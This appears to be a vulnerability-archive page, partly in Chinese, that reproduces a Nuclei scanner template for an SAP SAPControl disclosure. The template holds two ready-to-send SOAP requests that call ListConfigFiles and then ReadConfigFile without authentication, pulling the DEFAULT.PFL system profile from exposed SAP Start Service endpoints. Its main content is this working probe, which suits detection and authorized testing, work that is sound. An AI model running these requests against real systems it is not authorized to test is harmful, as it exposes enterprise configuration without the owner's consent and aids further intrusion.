---
title: 'sap-readconfig-disclosure: SAPControl Read DEFAULT.PFL - Disclosure'
cve: ''
severity: 中危
type: ''
vendor: sap
product: sap
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-readconfigfile-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/RfTlveDKiGikoxpwtKFAH9hd3OIoKrWm6BOOCemSiMo6403XVJZHLcM1Iv5bwr1nmvnYKnzxn7EJpSvyhszcM8qwMu_5bHLYRHOEieSnbo6BGXU
references:
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-read-defaultpfl-disclosure_28824
- https://cve.imfht.com/poc_detail/9251a104556877ad73f745532c800b5ea626f766
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://s4e.io/tools/sapcontrol-read-defaultpfl-disclosure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sap/sap-readconfig-disclosure.yaml
---

# sap-readconfig-disclosure: SAPControl Read DEFAULT.PFL - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RfTlveDKiGikoxpwtKFAH9hd3OIoKrWm6BOOCemSiMo6403XVJZHLcM1Iv5bwr1nmvnYKnzxn7EJpSvyhszcM8qwMu_5bHLYRHOEieSnbo6BGXU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：sap
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ReadConfigFile web method in combination with an unprotected ListConfigFiles call, allowing unauthenticated reading of the global DEFAULT.PFL profile.

## PoC

```yaml
id: sap-readconfig-disclosure

info:
  name: SAPControl Read DEFAULT.PFL - Disclosure
  author: LRVT,l4rm4nd
  severity: medium
  description: |
    Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ReadConfigFile web method in combination with an unprotected ListConfigFiles call, allowing unauthenticated reading of the global DEFAULT.PFL profile.
  reference:
    - https://help.sap.com/docs/SAP_NETWEAVER_700/1098b2396c531014be229f0b7ff0e0c6/95840a509ece466ce10000000a423f68.html
    - https://learning.sap.com/courses/technical-implementation-and-operation-i-of-sap-s-4hana-and-sap-business-suite/configuring-sap-systems-via-profile-parameters
    - https://sapbasissolutions.wordpress.com/2013/10/08/what-are-sap-default-start-instance-profiles/
    - https://help.sap.com/docs/SUPPORT_CONTENT/si/3362958690.html
    - https://community.sap.com/t5/technology-blog-posts-by-members/securing-the-sap-instance-agent-sap-start-service/ba-p/13486679
  metadata:
    max-request: 1
  tags: sap,sapcontrol,soap,config,disclosure

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:ListConfigFiles xmlns:ns1="urn:SAPControl"/>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers:
      - type: word
        part: body
        words:
          - "ListConfigFilesResponse"
          - "<configfiles>"
        condition: and
        internal: true

    extractors:
      - type: regex
        name: default_pfl
        part: body
        group: 1
        regex:
          - '<item>([^<]*DEFAULT\.PFL[^<]*)</item>'
        internal: true

  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:ReadConfigFile xmlns:ns1="urn:SAPControl">
              <filename>{{default_pfl}}</filename>
            </ns1:ReadConfigFile>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "ReadConfigFileResponse"
          - "<lines>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f0973534d527b22f71a933aae6c4ff81e6c714c6c04b2084f5f0d31c33e4c74602206cd6487a20a58d8f3bf2bdb289c5d3b97ddd849d9a17c8fc54bf88f9f475428d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-readconfig-disclosure-sapcontrol-read-default-pfl-disclosure.yaml`](../../pocs/2026/2026_sap-readconfig-disclosure-sapcontrol-read-default-pfl-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-readconfigfile-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-read-defaultpfl-disclosure_28824
- https://cve.imfht.com/poc_detail/9251a104556877ad73f745532c800b5ea626f766
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://s4e.io/tools/sapcontrol-read-defaultpfl-disclosure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sap/sap-readconfig-disclosure.yaml
